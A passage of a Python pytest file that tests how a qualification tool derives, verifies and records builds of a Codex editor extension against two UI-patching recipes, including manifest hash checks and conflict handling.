    source = patch.read_text(encoding="utf-8")
    assert '"package.json"' not in source
    entry = json.loads(listed.read_text(encoding="utf-8"))["builds"][0]
    assert entry["recipes"] == ["codex-ui-exact", "codex-tab-menu"] and "package.json" in entry["files"]


def test_an_earlier_entry_without_the_manifest_hash_agrees_with_a_full_candidate() -> None:
    listed = {"out/extension.js": "a" * 64, CODEX_ASSET: "b" * 64}
    assert vq.files_agree(listed, {**listed, "package.json": "c" * 64})
    assert not vq.files_agree({**listed, "package.json": "d" * 64}, {**listed, "package.json": "c" * 64})
    assert not vq.files_agree(listed, {**listed, CODEX_ASSET: "e" * 64})


def test_a_build_where_no_recipe_passes_gives_one_failure_line_per_recipe(tmp_path: Path) -> None:
    report = vq.qualify(bundle("codex", codex_files(web=CODEX_WEB.replace(CODEX_BRIDGE, ""))), passing, no_recipes)
    folder = tmp_path
    (folder / "codex-marketplace-win32-x64.report.json").write_text(json.dumps(report), encoding="utf-8")

    lines = vq.failed_summary(folder, "codex")

    assert len(lines) == 2
    assert "recipe `codex-ui-exact`" in lines[0] and "recipe `codex-tab-menu`" in lines[1]


def test_the_manifest_recipe_fails_alone_without_removing_the_exact_recipe() -> None:
    manifest = json.loads(codex_files(menu=True)["package.json"])
    manifest["contributes"]["menus"]["editor/title"] = []
    candidate = vq.derive(bundle("codex", {**codex_files(menu=True), "package.json": json.dumps(manifest).encode()}))

    assert candidate.recipes == ["codex-ui-exact"]
    assert candidate.failed[0]["anchor"] == "codex.manifest.tab-menu"
    assert "package.json" not in candidate.files


def test_a_build_listed_with_the_menu_alone_is_upgraded_by_a_later_exact_candidate(tmp_path: Path) -> None:
    patch, listed = repo_copy(tmp_path)
    assert vq.apply_candidate(menu_only_candidate(), patch, listed) == ["qualified-builds.json"]
    full = vq.derive(bundle("codex", codex_files(menu=True)))

    changed = vq.apply_candidate(full, patch, listed)

    assert changed == ["vendorUiPatch.ts", "qualified-builds.json"]
    builds = json.loads(listed.read_text(encoding="utf-8"))["builds"]
    assert len(builds) == 1 and builds[0]["recipes"] == ["codex-ui-exact", "codex-tab-menu"] and builds[0]["files"] == full.files
    assert vq.apply_candidate(full, patch, listed) == []


def test_a_menu_entry_with_another_manifest_hash_is_still_a_conflict_for_an_exact_candidate(tmp_path: Path) -> None:
    patch, listed = repo_copy(tmp_path)
    vq.apply_candidate(menu_only_candidate(), patch, listed)
    full = vq.derive(bundle("codex", codex_files(menu=True)))
    other = vq.Candidate(full.vendor, full.version, full.source, full.target, full.profile, {**full.files, "package.json": "f" * 64}, full.recipes)

    with pytest.raises(ValueError, match="already listed with different files"):
        vq.apply_candidate(other, patch, listed)


@pytest.mark.skipif(
    not (vq.EXTENSION / "out" / "vendorUiPatch.js").is_file(),
    reason="needs the compiled settings extension (npm run compile); the validators CI jobs do not build it",
)
def test_a_menu_only_candidate_is_checked_on_a_patched_manifest_copy_and_reported_as_such() -> None:
    candidate = menu_only_candidate()
    files = codex_files(web=CODEX_WEB.replace(CODEX_BRIDGE, ""), menu=True)

    checks = vq.verify(bundle("codex", files), candidate)

    assert len(checks) >= 2 and all(item["ok"] for item in checks)
    assert any("patched copy adds the Nexus route once" in item["name"] for item in checks)
    report = {"vendor": "codex", "source": "marketplace", "target": "win32-x64", "version": "26.1120.50957", "status": "qualified",
              "checks": checks, "candidate": candidate.as_json()}
    assert "checks passed on a patched copy of the manifest; no adapter file was checked." in vq.describe(report)
